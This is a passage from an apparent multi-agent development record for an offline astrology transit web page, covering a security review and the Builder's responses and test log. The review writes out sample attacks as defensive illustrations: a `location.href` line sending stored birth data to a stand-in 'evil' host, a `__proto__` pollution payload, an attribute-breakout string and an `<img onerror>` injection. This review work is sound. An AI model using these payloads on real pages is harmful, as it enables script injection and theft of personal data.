| P3 | **A crafted record that produces `NaN` longitudes renders silently as "no active transits".** My check confirms `NaN <= orb` is `false`, so a NaN separation is silently *not* a transit — the wheel and table are empty and consistent, and the page looks like a calm sky rather than an error. This is a **silent failure** (Art. 17). Reachable from P2, from a crafted `#asof` (P7), or from the library returning NaN for an out-of-model instant. | High | Medium | Validate at every numeric boundary: coordinates, resolved instant, all 10 transiting longitudes and all natal longitudes. If a required longitude is non-finite, show the error banner and refuse to draw (the existing AC-40 path), and/or list the affected body as unavailable. Add the NaN-aspect case to the Step 9 Node fixtures. |
| P4 | **Prototype pollution if the Builder "merges defaults with the stored object".** `JSON.parse` alone is safe (confirmed [RAN]); a naive recursive deep-merge of `{"__proto__":{…},"constructor":{…}}` is **not** (confirmed [RAN]). A polluted `Object.prototype` can flip later `if (opt)` branches and, if any code does string building from `toString`, change behaviour. | Medium | Low — needs a specific (but common) merge idiom | Do not deep-merge untrusted JSON. Read only the known keys into locals with explicit type checks; reject `__proto__`/`constructor`/`prototype` keys; if a merge is unavoidable, use `Object.create(null)` targets and skip those keys. One-line guard: `JSON.parse(s, (k,v)=> (k==="__proto__"||k==="constructor")? undefined : v)`. |
| P5 | **Injection if `innerHTML`/`insertAdjacentHTML` ever touch a variable.** User-controlled strings are the place name (manual path, if the Builder adds a free-text label), the coordinates as typed, the IANA zone, and any later description/source text. My `inj.html` run shows what is reachable under the Architect's own CSP: (i) a crafted place `Roma" onmouseover="…` placed into a `data-` attribute by string concatenation **breaks out of the attribute** and installs a live event handler; (ii) an `<img onerror>` inserted by `innerHTML` **executes despite `script-src 'unsafe-inline'`**; (iii) an injected `<script>` does not run. So the live primitive is innerHTML + an event-handler attribute, and it runs arbitrary script in the file:// origin — which can read `astr.v1.natal` (P1) and navigate away to exfiltrate it (P6). | High (if reached) | Low as designed — the Architect states "all text through `textContent`, never `innerHTML` with user data" — but **contingent**: one lapse anywhere in L5/L6 re-opens it | **Rule, precisely:** in L5/L6 no dynamic value may reach a parser. Text → `textContent` only. Attributes → `setAttribute`/`dataset` with values validated against a whitelist (tz against `Intl.supportedValuesOf("timeZone")` + aliases; lat/lon as finite numbers; ids from fixed internal keys). Elements → `createElement`/`createElementNS`; never build markup by concatenation. `innerHTML`/`insertAdjacentHTML`/`outerHTML`/`document.write` may appear **only** with a literal string containing no interpolation. Add a Step 9 grep test: those four APIs must appear with no `${...}`, no `+` and no variable inside the argument. Note the subtlety I verified: attribute-context injection is a *different* hole from text-context — `textContent` is safe for text but does not make `setAttribute(el, name, "<script>…")`-style concatenation safe. |
| P6 | **The meta CSP cannot stop injected inline script, and does not restrict navigation.** The policy is `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; connect-src 'none'`. `'unsafe-inline'` is required for a single file, and my run proves it lets an injected `onerror` run. `connect-src 'none'` blocks `fetch`/XHR/beacon, but there is no `navigate-to` and no `form-action`, so `location.href="https://evil/?.."+localStorage.astr.v1.natal` is a live exfiltration path once P5 is reached. Also, a **meta-delivered CSP ignores `frame-ancestors`**, so the page cannot forbid being framed (P13). | Medium | Medium (conditional on P5) | **Keep the CSP** — it is cheap and it structurally enforces AC-02 (zero network) against the page's own code *and* against injected `fetch`. Add `form-action 'none'` and `base-uri 'none'` (object-src is already covered by `default-src 'none'`). But be honest in the record: the CSP is an *accident/zero-request guard*, **not an XSS defence**. The only anti-injection defence is P5. Do not claim "we have a CSP, so injection is handled". |
| P7 | **The `#asof=` verification hook is an attack surface and a persistent DoS of the real-time promise.** (a) Its instant is parsed from the URL; if it is not validated, `#asof=abc` (NaN) or `#asof=1e300` reaches the engine and produces a blank wheel silently (P3) or throws. (b) While `state.mode="verification"` the real-time timer is suspended; a crafted/bookmarked link, or a local page that loads the file with a hash, pins the page on a frozen instant — the opposite of what the operator asked for — with only a banner as the way out. (c) If the Builder ever interpolates the hash text into the banner via `innerHTML`, that is P5 again. | Medium | Medium — any crafted link or bookmark | Validate the hash instant: finite **and** inside 1900–2100, else reject with a visible message (do not silently render). Add an explicit, obvious "Torna all'ora reale" control that clears the hash and resumes the timer. Put the frozen instant in `document.title`. Never interpolate the hash into HTML (use `textContent`). Recognised part: same class as Step 5 A9 (user-reachable frozen state, bookmark indistinguishable) — I add the script/hash-validation and DoS angles. |
| P8 | **`Astr.verify(instantMs, birthObject)` is a global that accepts an arbitrary birth object.** If `computeSnapshot` derives natal points from the passed object rather than from the fixed A6 set, a call with 10,000 "natal points" makes an O(10×N) transit list and a huge DOM — a freeze reachable from the console, an injected script, or a test harness. | Low | Low — needs script access, which is not a normal user path | `computeSnapshot` must take natal points only from the fixed A6 set (10 bodies + Asc + MC) and ignore unknown keys; cap the array. `Astr.verify` is fine to keep for Step 9; record that it is a script-reachable surface, not a user feature. |
| P9 | **One wrong row in the bundled place list silently produces wrong charts for that city.** The Architect's proposed check ("every row's tz must be a name `Intl` accepts") only proves the name is *valid*, not that it is the *right* zone for the place — a valid-but-wrong zone passes and every user of that city gets a plausible wrong chart (the Lampedusa/Kashgar failure the Architect saw with `tz-lookup` is exactly this class). | Medium | Low-Medium — one data-entry slip; affects all users of that row | At Step 9, cross-check **every** row against an independent source (the GeoNames `timezone` column the list is built from, plus a second reference such as a published zone list or `tz-lookup`, flagging disagreements for human review rather than trusting either). A row whose zone cannot be confirmed is removed, not shipped. |
| P10 | **Vendored blob tampered or truncated.** The 116,424 B library is a black box; if the block is edited, truncated, or a stray `</script>` is introduced, `Astronomy` is missing or throws on the first call. The recorded SHA-256 (R2) catches it only if someone runs the check; if nothing checks, the failure mode varies between "blank wheel" and "wrong positions". | Medium | Low (local tampering only) | At startup, assert `typeof Astronomy !== "undefined"` and that one known function exists, with a visible "motore astronomico non disponibile" banner if not. Optionally compute SHA-256 of the vendor `<script>`'s `textContent` (WebCrypto is available in the `file://` secure context) and compare to the recorded hash, surfacing a mismatch as a banner — this makes tampering *visible* (Art. 17). Keep the hash in the cycle record regardless. |
| P11 | **The library returns NaN/undefined for one body while others render.** An out-of-model instant (P3/P7) or a boundary case can make exactly one of the ten longitudes non-finite. Phase-shift: the missing body's transits silently vanish; the wheel and table still agree, so AC-54 holds while the page is quietly incomplete. | Medium | Low | Per-body finite check; on failure, show the banner and mark that body unavailable rather than omitting it. The "no transit" state (AC-41) must stay distinct from "computation unavailable" (AC-40). |
| P12 | **`localStorage` failure is handled, but "Cancella dati" gives false confidence.** The Architect wraps storage and shows a notice on throw (good). The erase button clears only this origin's copy; a sibling page may already hold a copy (P1). | Low | Low | Keep the try/catch (both `get` and `set`, which can each throw in private mode). Reword the erase control's help text to say it removes the page's stored copy, nothing more. |
| P13 | **The page can be framed by a local page (meta CSP cannot set `frame-ancestors`).** If `file://` framing works on the target browser, a hostile local page can iframe the astr page — UI redressing, and it can set the child's `#asof` hash to force the frozen state (P7) without reading the child DOM. | Low-Medium | Theoretical — depends on `file://` iframe behaviour, which Step 3 found partly blocked (a parent cannot read an iframe's DOM under `file://`; whether it can *load* one was not settled) | No fix is available through a meta CSP. Mitigation is limited to P7's "return to real time" control being obvious. Record as an accepted residual; if the operator later adds a true HTTP origin, a header CSP with `frame-ancestors 'none'` closes it. |
| P14 | **Rapid resize / oversized hash thrash layout.** A resize listener that rebuilds the SVG per event, or a very long `#asof` echoed into a banner, causes avoidable re-render work. | Low | Low | Debounce resize/re-render (e.g. `requestAnimationFrame` coalescing); bound the accepted hash length and validate it (P7). 10-body compute is 0.18 ms [Step 3 RAN], so the compute is never the bottleneck. |
| P15 | **Clock/DST change while open; two tabs.** Same class as Step 5 Q3 (last-writer-wins on the versioned key; a clock off by minutes stays inside the sanity range). Already covered there; only the storage-write race is new and it is minor (derived values are recomputed). | Low | Medium | Already mitigated by versioned-key + inputs-only storage; no new action. |

#### Explorer alternatives — only where they add a surface Approach A lacks

I do not re-rank them (Step 5 did). I name only the *new attack surface*, if any:

- **Alt 5 "Pacchetto a strati" / Alt 6 "viewer without engine" (ephemeris as a data artifact).** New surface: the page ingests an *unverified* packet (or a time-limited slice). A forged or corrupted packet delivers **wrong positions with no error** — the positions are now data the page trusts, and the packet's own self-test pairs are self-referential (Critic X5.1). A declared frame/time-scale in the packet is not evidence the numbers match it. Also a **self-contradiction the Explorer did not notice**: its loading mode (ii) is `<script src="ephemeris.js">`, but the page's own meta CSP is `script-src 'unsafe-inline'` with no `'self'`, so **the page would block its own sibling engine script** unless the CSP (and thus AC-02's enforcement) is loosened. The `<input type=file>` mode adds a user step against AC-19. Hardening if ever pursued: the packet must be authenticated (hash) *and* generated from an engine different from the AC-23 reference; the loader must verify integrity and reject a moved frame — none of which Approach A needs because its engine is code, not input.
- **Alt 4 "Il cono" (birth-time interval).** New surface: an end-before-start / overlapping-interval validation hole and a doubled input surface; the "possibile" set is a wider, fuzzier output a user can over-trust. No security gain over the switch it replaces; combined with Alt 5/6 it would compose the packet risk (P-alt above) with a wider chart state.
- **Alt 3 "Tavola anatomica" (numbered discs, glyphs to legend/table) and Alt 2 (radial lanes).** These **reduce** surface: the wheel carries digits and plain SVG shapes (constants), removing the exotic-glyph/font path from the diagram. No new attack surface; if adopted, the injection rule (P5) is unchanged and there is less to render.
- **Alt 1 "Cancelli", Alt 7 "motion tails".** Purely visual re-encodings; no new security surface. (Alt 1's AC-50 conflict is the Critic's X1.1.)

### Fault tolerance assessment

| Dependency / failure | What happens now (as designed) | Degrade visibly? | Gap |
|---|---|---|---|
| Vendored blob missing/truncated | First library call throws or `Astronomy` is undefined; `window.onerror` → banner | Only if a presence check exists | **Add P10's startup assertion**; without it the first throw may be caught by the tick's `try/catch` and shown as a generic banner, which is acceptable but less precise |
| Library returns NaN for one body | That body's transits silently vanish; wheel and table still agree | **No** | **P11** — per-body finite check |
| `Intl` absent, or throws for a zone | `RangeError` on a bad zone is currently uncaught in the manual path unless wrapped | Field error if wrapped | Feature-detect `Intl.DateTimeFormat`/`formatToParts`/`supportedValuesOf` at startup and show "browser non supportato"; wrap every zone use |
| `localStorage` throws (private mode, quota, SecurityError) | Wrapped with a notice (good); **both** read and write must be wrapped | Yes | Ensure the property *access* (`localStorage.getItem`) is inside the `try`, not only `setItem` |
| Clock NaN / far out of range / `Date.now()` wrong by minutes | Architect's sanity range (2020–2100) shows the banner for wild values; a minutes-wrong clock stays inside and is only visible via AC-20 | Yes for wild values | AC-20's display is the only signal for small errors (Critic Q5); accepted |
| `crypto.subtle` absent (only if P10's hash check is added) | Hash check cannot run | Should be a non-blocking notice, not a hard failure | Feature-detect; degrade to "hash non verificato" |
| Corrupted stored record | Parsed and rendered (bad) | **No**, unless P2's schema validation is added | **P2/P3** |
| Failed tick mid-run | Architect keeps last DOM with a "DATI NON AGGIORNATI" overlay and retries (AC-40) — good | Yes | None; recovery time is the retry period (≤30 s) |
| Two tabs | Last writer wins; each recomputes from inputs | Mostly | Same class as Step 5 Q3 |

**Recovery / data integrity.** The design recovers from a failed tick by design (stale overlay + retry). It does **not** recover from a corrupted stored record until P2 lands (it would render garbage), and it does not distinguish "engine unavailable" from "no transits" until P11 lands. Those two are the fault-tolerance items that matter; the rest degrade visibly.

### Abuse scenarios

Concrete, each producing an unintended-but-valid outcome:

1. **A local page harvests the birth data.** The operator opens any other local HTML in the same profile (the `epicycles*.html` here, a downloaded demo). It reads `astr.v1.natal`, and because *that* page has no CSP, it POSTs the birth date/time/place to a server. The astr page is not involved. → P1. The page's privacy wording must not claim more than it can enforce.
2. **A buggy sibling page corrupts the record and the sky goes quiet.** A half-written or mistyped `astr.v1.natal` (or a JSON edit by a curious user) makes one longitude NaN; on load the page shows an *empty, consistent* wheel and table. The user sees "nessun transito attivo", not an error, and may believe it. → P3 (the sharpest Art. 17 violation I found, because the output is plausible).
3. **A shared/bookmarked link freezes the real-time page.** The operator shares a URL with `#asof=…`, or bookmarks one; later visits open pinned to a past instant with the timer suspended. At a glance it looks like the live page. → P7 (same class as Step 5 A9; the added angle is that a *crafted* link is enough and the hash instant is an unvalidated input).
4. **A wrong (but valid) zone row ships.** One of the ~300 place rows carries a valid IANA name that is not the right zone for that city; every user of that city gets a plausible wrong chart, and the AC-11 block looks correct because the offset matches the (wrong) zone. → P9.
5. **The page is used as the authority for a birth time it cannot know.** A pre-1970 birth in a region whose historical offset IANA merged into another zone yields a plausible chart the user trusts; the page cannot know the truth, only the database's best effort. → partially visible (D4 caution note); the abuse is the *trust*, not a defect.
6. **Nearest-city selection hides a real coordinate error.** A user born in a small comune picks the nearest listed city (up to ~0.5° of longitude error, ≈0.9° of Ascendant); the chart is "valid" and wrong at the margin. → documented residual; the manual path is the honest alternative.
7. **An aspect lands exactly on the orb limit.** Legitimate and intended (AC-28 tests it), not abuse — but with the 1° Moon orb a one-minute clock/ΔT difference can flip a Moon transit across the boundary between refreshes. The design shows this as an appearing/disappearing transit (AC-36); it is correct, not a defect, and I note it only so it is not mistaken for a bug.

### Verdict

**SURVIVES adversarial review: conditionally.**

No **Critical** vector exists. The design is a local, offline, personal-use page whose worst outcomes are wrong charts and local-data exposure, not remote compromise or data loss at scale. The most severe *practical* vectors are **P5/P6** (injection → arbitrary script → exfil via navigation, which the `'unsafe-inline'` CSP cannot stop) and **P3** (NaN → a silently empty but plausible chart), with **P1/P2** (shared-origin exposure and integrity of the stored record) close behind. All are avoidable with cheap, mechanical controls.

**Conditions required before acceptance (each High item gets a hardening path above):**
1. **P5 — the injection rule, enforced.** No dynamic value to a parser: `textContent` for text, `setAttribute` for validated attributes, `createElement(NS)` for elements; `innerHTML` only with interpolation-free literals. Add the Step 9 grep test for `innerHTML`/`insertAdjacentHTML`/`outerHTML`/`document.write` with no variable in the argument. (This is the load-bearing condition: with it, P2/P3/P6 lose their escalation, without it they compose into script execution and exfiltration.)
2. **P2/P3/P4 — validate everything that crosses a trust boundary.** Schema-validate the stored record on load (typed, ranged, whitelisted tz, no `__proto__`/`constructor`); never deep-merge it; finite-check *every* longitude and the resolved instant; distinguish "unavailable" from "no transits". NaN-aspect fixture in Step 9.
3. **P7 — validate the verification hook and make it escapable.** Reject a non-finite/out-of-range `#asof` instant visibly; add an obvious "Torna all'ora reale"; put the frozen instant in `document.title`; never interpolate the hash into HTML.
4. **P1 — state the privacy boundary honestly.** The "nothing leaves the device" claim becomes "questa pagina non invia dati", plus the shared-`file://`-origin caveat and what "Cancella dati" really erases.
5. **P9 — independently cross-check every place-list zone row at Step 9**, and drop rows that cannot be confirmed.
6. **P10/P11 — degrade visibly on dependency failure.** Startup `Astronomy` presence check (and the optional vendor-hash check); per-body finite check with the banner.
7. **P6 — keep the CSP, but do not misrepresent it.** It enforces "zero network" and blocks injected `fetch`; it is **not** an XSS control. Add `form-action 'none'` and `base-uri 'none'`; accept that a meta CSP cannot set `frame-ancestors` (P13 residual).

**Remaining risk after hardening (accepted):** P1 in full (the shared `file://` origin cannot be closed from inside the page — other local files can always read and overwrite the key); P13 (meta-CSP framing limitation, browser-dependent); P8 and P14 as low-severity script/rendering surfaces; the trust-the-tool abuse scenarios (4–6), which are answered by visible notices, not prevention.

**Note for the Arbiter.** These conditions are all design/code obligations for Step 7 and mechanical checks for Step 9; none requires reopening Step 2 or a change to any acceptance criterion. P5 and P2/P3 are the two that must be honoured before Step 7 is accepted; the rest may be verified at Step 9.

This session did not write the deliverable, did not start Step 7, did not close the cycle, and did not commit to git. The only file changed in `C:\projects\astr` is this append to `.swhouse/cycles/current.md`; all scratch work is under `C:\Users\U422756\AppData\Local\Temp\opencode\destroy6`.

## Step 7 — Builder

[BUILDER]: I read Steps 1–6 in full (A1–A13, AC-01…AC-61, the UX Coherence Checks, D1–D6, the D5 revision, Critic A1–A12/M1–M6, Destroyer P1–P15 and the acceptance conditions), `agents/05-builder.md`, the Step 7 section of `protocols/operational-cycle.md`, the validation matrix, and Constitution Art. 5, 16, 17, 20. I built the deliverable and **ran it**; the Self-Test Log below carries actual observed output. I stayed in step: I did not start Step 8, did not close the cycle, did not commit.

**Confidence:** Medium-High. High on the pure core (ephemeris frame, aspect engine, truncation, time resolver, houses) — every item was executed with observed output. Medium on the DOM/view behaviour: the wheel, table, de-overlap and empty state were rendered and inspected in headless Edge/Chrome (observed), but true click/selection and Firefox could not be automated here (D6), so those stay PENDING_HUMAN.

**Assumptions:**
- D1–D6 stand as recorded, with D5 **revised** (Wikipedia only; no Alli content, name or concept anywhere in the page).
- The shipped artifact is **one file** (`transiti.html`) with **no runtime build**; the small Node assembly step (`tools/build.mjs`) is a development convenience only. A "build" exists for tests and for the later D1 "scorporo", not at runtime.
- The vendor blob is embedded byte-for-byte; its SHA-256 is checked (`F41139…D14E6`).
- Orbs (A8), the 0.1° tolerance (A9), the 1900–2100 range (A10), Placidus with |φ| ≥ 66.5° suppression (D3), gap-rejection (D4) and the pre-1970 note (D4) are taken as accepted.

### Unresolved issues (flagged before proceeding)
- **AC-02 (zero network, Must-have) cannot be *proved* by me.** DevTools remote debugging is disabled by policy on this machine (confirmed again: the browser prints "DevTools remote debugging is disallowed by the system admin"). I reduced it to static evidence (no `<script src>`/`<link>`/`<img>`/`fetch`/`XHR`/`@import`; a single user-clickable `<a>`), which is consistent with zero requests but is **not** a network-log. Status: **PENDING** (Step 9 must read the DevTools Network tab, or `--log-net-log`).
- **AC-47/AC-51/AC-39 (selection click/Esc/keyboard, Must-have/Should-have) are not automated.** No browser-automation driver is available (D6 undecided); the handlers are wired and reviewed, not executed. Status: **PENDING_HUMAN** with concrete steps in the log.
- **Firefox (AC-01/AC-58, Must-have) is not installed.** All glyph work was observed in Edge 157 and Chrome 157 only. Status: **PENDING_HUMAN**.
- **A true 360×640 viewport cannot be created in headless here** (Edge and Chrome both enforce a ~500 px minimum layout width). At the enforced 504 px the document has no horizontal overflow (`scrollWidth` 489 ≤ 504) and the CSS stacks the form below 560 px, but the literal 360 px check is **PENDING_HUMAN**.
- **The bundled place list is a plan, not a measured dataset.** 121 well-known places (Italian cities + national capitals); every zone name is validated against `Intl`, but the Destroyer's P9 requirement — an independent cross-check of each row's zone against GeoNames/`tz-lookup` — is **deferred to Step 9**; rows that cannot be confirmed must be dropped, not shipped.
- **AC-34 (applying/separating) and AC-31 (retrograde) are computed and shown but not yet compared to an independent reference** (Step 9).
- **The shown lower-bound of the geometry.** The AC-59 de-overlap cap is 4 radial lanes; a cluster larger than 4 within ~11° overflows to the cap lane (documented residual, Critic X2.2). The wheel stays truthful (true longitudes via radial stems) but two discs may then sit in the same lane. Not hit by the AC-59 fixture.

### Responses to Critic findings (Step 5)
| Finding | Resolution |
|---------|-----------|
| **A1** — the only in-browser test was at J2000, where the date/J2000 ecliptic coincide; a wrong rotation is ~1.4° at 1900/2100. | **Resolved.** The adapter uses `Rotation_EQJ_ECT` (date ecliptic) and never `Rotation_EQJ_ECL`. `tests/ephemeris.test.mjs` measures the date-vs-J2000 difference at **1900-01-01 (−1.3918°)** and **2100-12-31 (+1.3983°)** and checks the adapter against the Horizons date-ecliptic values recorded in the cycle at all 4 instants. Both PASS. |
| **A2** — AC-27 needs *truncated* arcminutes; naive rounding gives 60′ at 29.999°. | **Resolved.** `src/format.js` floors arcminutes; `tests/core.test.mjs` pins 29.999→"Ariete 29°59′", 29.99999→same, 30.000→"Toro 0°00′", 359.999→"Pesci 29°59′", 0.000→"Ariete 0°00′", 119.9999→"Cancro 29°59′", 120→"Leone 0°00′". All PASS. |
| **A3** — "independent" references share JPL ancestry; approach A had no dense sweep. | **Partially resolved / deferred.** (a) I added an independent *frame* anchor at two epoch ends and compared against the Horizons values **recorded in the cycle** (not produced by me). (b) The dense-sweep caveat is **not** closed here; it is a Step 9 Scientist task and is carried in the log as PENDING. The page does not claim an accuracy figure (the Architect's "no ≤0,1° line in the page" decision is honoured). |
| **A4** — blocked automation was conflated with blocked inspection. | **Mitigated.** I used `--dump-dom` + `--screenshot` (available) for the automated checks, and wrote concrete manual steps for the DevTools Network tab and the click/hover/Esc actions. AC-02 is left PENDING, not asserted. |
| **A5** — Firefox/glyph risk inside SVG. | **Mitigated.** The wheel does **not** depend on emoji-capable fonts: bodies are numbered SVG discs (digits only) and signs carry **Latin names** (`tspan.sign-name`); glyphs (with U+FE0E + symbol font stack) appear only secondarily in the legend and the table's first column. The SVG was exercised in Edge/Chrome via `--dump-dom`/screenshots; an SVG-glyph check was not needed because the wheel carries no exotic glyph in a load-bearing position. Firefox remains PENDING_HUMAN. |
| **A6** — the `Astronomy` global is not enforced to stay in C2. | **Resolved.** `tools/build.mjs` fails if `Astronomy.` appears in any `src/*.js` except `src/ephemeris.js`; `tests/static.test.mjs` re-checks the shipped file (12 occurrences, all inside the ephemeris block). Houses receive sidereal time/obliquity only via the adapter. |
| **A7** — the 0.1° Asc/MC tolerance is a *computation* tolerance, not the displayed chart's. | **Resolved (page note).** The interpreted block and the "ora del dispositivo" line tell the user the device clock drives everything; the cycle record states the input-minute uncertainty. No unverifiable accuracy claim is put in the page. |
| **A8** — descriptions are traceable, not correct; the label wording matters. | **Resolved.** `tests/core.test.mjs` checks non-empty text, all three slots present, uniqueness over all 600 triples, `nature` equals the aspect table (tesa/fluida) for the four non-conjunction aspects, and that the conjunction's nature varies with the bodies (coerente/dinamica/intensa, all observed). The log says "traceable", never "verified correct". |
| **A9** — the `#asof` hash is a user-reachable frozen state. | **Resolved (page).** A valid `#asof` shows a red "ISTANTE DI VERIFICA — non è l'ora attuale" banner, suspends the timer, sets `document.title`, and offers a **Torna all'ora reale** button; an invalid/out-of-range hash is rejected with a **persistent** notice and the page stays on real time (observed). |
| **A10** — the render plan mixed "full swap" and "keyed patch". | **Resolved.** ONE strategy, stated in `src/app.js`: full fragment swap. Each tick builds a new wheel fragment and a new table fragment, then inserts both in a single synchronous function; the hosts are never replaced. |
| **A11** — ΔT sign/magnitude is not pinned. | **Resolved.** `Astr.ephemeris.deltaTSeconds()` (Espenak–Meeus via the library). Test: ΔT(2026-11-15) = **75.589 s** (≈75.6), ΔT(1900-01-01) = **−2.759 s** — the sign pin. Both PASS. |
| **A12** — probe window, stale DST choice, recalled place data. | **Mitigated.** The resolver probes ±48 h (widened from ±36 h); a stored record is fully re-validated on load and discarded visibly if invalid; the place-list provenance limit is carried to Step 9 (P9). |
| **M1–M6 (single-model blind spots)** | M1→A1 (epoch-diverse test); M2→A2 (stated truncation); M3→A3 (independent frame anchor; dense sweep deferred); M4→A4 (manual vs automated separated; AC-02 PENDING); M5→Alt 2/Alt 3 adopted (radial lanes + numbered discs, rendered and measured); M6→A9 (verification state made visible and escapable). |

### Responses to Destroyer findings (Step 6)
| Finding | Resolution |
|---------|-----------|
| **P1** — birth data readable by every local page (shared `file://` origin). | **Mitigated + honesty applied.** The footer no longer claims "nothing leaves the device" unqualified; it says "questa pagina non invia dati" and states that other local files in the same profile can read `localStorage`, and that "Cancella dati" removes only this page's copy. Residual accepted: inherent to `file://`. |
| **P2/P4** — a crafted stored record yields a wrong chart/crash; prototype pollution via deep-merge. | **Resolved.** On load: `JSON.parse` with a reviver that drops `__proto__`/`constructor`/`prototype`; then explicit typed/range schema validation (date range, `hh:mm`, `placeIndex` integer in range or `manual{finite lat/lon, zone whitelisted via Intl}`); any failure discards the record with a **visible** message. **No deep-merge anywhere.** |
| **P3/P11** — NaN longitude silently becomes "no transits". | **Resolved.** `computeSnapshot` finite-checks the instant and **every** transiting longitude; a non-finite value returns `{status:'error', reason}` (banner + stale overlay), never an empty-but-plausible chart. Test: poisoning `Saturno`'s longitude to NaN produced **status=error**, not zero transits. |
| **P5** — injection if user data reaches `innerHTML`. | **Resolved.** Text → `textContent`; attributes → `setAttribute` with validated values; elements → `createElement`/`createElementNS`. `.innerHTML =`/`insertAdjacentHTML(`/`.outerHTML =`/`document.write(` appear **nowhere** (static test PASS). |
| **P6** — CSP is not an XSS control; no `form-action`/`base-uri`. | **Resolved + honest.** CSP kept as a zero-request guard with `form-action 'none'` and `base-uri 'none'`; the meta comment and the cycle record state it does **not** stop injected inline script. `frame-ancestors` cannot be set by a meta CSP (P13 residual accepted). |
| **P7** — the `#asof` hook: unvalidated, DoS of real time, injection vector. | **Resolved.** The instant is validated finite and within 1900–2100 else **rejected visibly** (persistent notice); an obvious **Torna all'ora reale** clears it; the frozen instant is in `document.title`; the hash is never interpolated into HTML. |
| **P8** — `Astr.verify` could accept an arbitrary birth object. | **Mitigated.** `computeSnapshot` uses only the fixed A6 point set (10 bodies + Asc/MC from `computeHouses`); unknown keys are ignored. `Astr.verify` is documented as a script-reachable surface, not a user feature. |
| **P9** — a valid-but-wrong zone row ships. | **Deferred to Step 9** (see Unresolved). Every row's zone is `Intl`-valid (test PASS) but not yet independently cross-checked. |
| **P10/P11** — vendored blob tampered/truncated; one body NaN. | **Resolved.** Startup checks `Astr.ephemeris.hasEngine()` and shows "Motore astronomico non disponibile" if absent; per-body finite check (P11 above). Vendor SHA-256 recorded and re-checked in `tests/static.test.mjs`. |
| **P12** — "Cancella dati" false confidence. | **Resolved (wording).** The erase control's help text says it removes only this page's stored copy. |
| **P14** — resize/hash thrash. | **Mitigated.** The tick is a 30 s `setTimeout` chain (not `setInterval`); heavy hash text is not echoed into the DOM. |
| **P13/P15** | Accepted residual (framing limitation; two-tab last-writer-wins on the versioned key) — documented, not fixed this cycle. |
| **Condition 1 (P5 enforced)** | Done (static test). |
| **Condition 2 (validate the trust boundary)** | Done (P2/P3/P4 tests). |
| **Condition 3 (validate + escape the hook)** | Done (P7). |
| **Condition 4 (honest privacy wording)** | Done (P1). |
| **Condition 5 (cross-check every zone row)** | Deferred to Step 9. |
| **Condition 6 (degrade visibly on dependency failure)** | Done (P10/P11). |
| **Condition 7 (keep CSP, don't misrepresent it)** | Done (P6). |

### Implementation plan
**Shipped artifact.** `C:\projects\astr\transiti.html` — one self-contained HTML page, 212,180 bytes, SHA-256 `55198C98790DD2D6C9C2E56F7AC4E1F9ACC7CB4F6AB1FF8F201274433C6F4E31`. Opens by double-click (`file://`). No runtime build.

**Layout (Approach A, layered pure core + one immutable snapshot + SVG view):**
- `vendor/astronomy.browser.min.js` — MIT library 2.1.19, embedded verbatim (116,424 B, SHA-256 `F41139A87941EA017AB902B954C9389FA27EA72083D7FAB4971756D7769D14E6`), preceded by its MIT notice.
- `src/data.js` (L0) — signs, bodies, points, aspects, orbs + table, keyword table, 121-row place list, source descriptor.
- `src/ephemeris.js` (L1, C2) — **the only file with `Astronomy.`**; `(bodyKey, instantMs) → lon`, speed, sidereal time, obliquity, ΔT. Tropical, geocentric, apparent ecliptic **of date** (`Rotation_EQJ_ECT`).
- `src/houses.js` (L1, C3) — Asc/MC with an explicit east-of-the-meridian rule, Placidus iteration, `undefined` state at |φ| ≥ 66.5° (D3).
- `src/timeres.js` (L2, C4) — `Intl`-based local→UTC resolver returning `ok`/`gap`/`ambiguous` with candidates and offsets; ±48 h probe.
- `src/format.js` — sign + degree + **truncated** arcminute (AC-27); orb display.
- `src/describe.js` (L4, C6) — returns `{text, nature, source}` from one keyword table; the pluggable-source seam.
- `src/engine.js` (L3, C5) — `computeNatal`, `computeSnapshot` (immutable); aspect detection (shortest arc, inclusive orb with 1e-9 tolerance), applying/separating from relative speed, retrograde, orb-sorted deterministic list, per-body finite checks.
- `src/view.js` (L5, C7) — DOM only; SVG wheel (numbered discs, Latin sign names, radial-lane de-overlap with cap 4 and true-longitude stems, aspect lines styled by dash+width+label), table, legend. Reads only from one Snapshot.
- `src/app.js` (L6, C8) — form, validation, schema-checked storage, 30 s timer, visibility/focus recalc, clock sanity, stale overlay, banners, selection, `#asof` + `Astr.verify` hook; full-fragment atomic swap; no dynamic value to a parser.
- `src/page.css`, `src/page.template.html`, `tools/build.mjs` — presentation and the dev-only assembly step.

**Test/evidence files:** `tests/harness.mjs`, `tests/core.test.mjs`, `tests/ephemeris.test.mjs`, `tests/static.test.mjs`, `tests/browser/{seed.html,parse_dom.mjs,view_harness.html}`, screenshots `tests/browser/shot-*.png`, harness generator `tools/make_view_harness.mjs`.

**How to reproduce:** `node tools/build.mjs`; then `node tests/core.test.mjs`, `node tests/ephemeris.test.mjs`, `node tests/static.test.mjs`; browser: `node tools/make_view_harness.mjs` and load `tests/browser/view_harness.html`, or seed `tests/browser/seed.html` then open `transiti.html`.

**Deliberate non-features (kept out this cycle):** Alt 1 (gate arcs — would break AC-50), Alt 4 (birth-time interval — Step-2 reopen), Alt 5/6 (packet / viewer without engine — AC-01/02 + independence), Alt 7 (motion tails — scope), Alt 8 second voice (D5).

### Self-Test Log (mandatory)
All commands were executed in this session. Node 26.13.1; Edge 157.0.4341.60; Chrome 157.0.8103.51.

| Component | Test method | Actual output | Result |
|---|---|---|---|
| Build / assembly (`tools/build.mjs`) | `node tools/build.mjs` | `Wrote …transiti.html` / size 212180 bytes / sha256 `55198C…6F4E31` / vendor sha256 `F41139…D14E6` / `seam OK` | PASS |
| Vendor blob | `Get-FileHash vendor/astronomy.browser.min.js` | `F41139A87941EA017AB902B954C9389FA27EA72083D7FAB4971756D7769D14E6` (matches cycle record) | PASS |
| C2 seam guard | `tools/build.mjs` refusal + `tests/static.test.mjs` | build earlier FAILED with `Astronomy. found outside … src/houses.js` (comment); after fix 12 occurrences, all in the ephemeris block | PASS |
| C2 frame (Critic A1) | `node tests/ephemeris.test.mjs` | date − J2000 for Giove: **−1.3918° at 1900-01-01**, **+1.3983° at 2100-12-31**; adapter equals the date-ecliptic variant | PASS |
| C2 accuracy vs **recorded** Horizons (4 instants × 10 bodies) | `node tests/ephemeris.test.mjs` | per-body degrees: 1900 max 0.0017; J2000 max 0.0031; 2050 max 0.0035; **2100 max 0.0218 (Luna)**. Overall worst 0.02183° ≤ 0.1° | PASS |
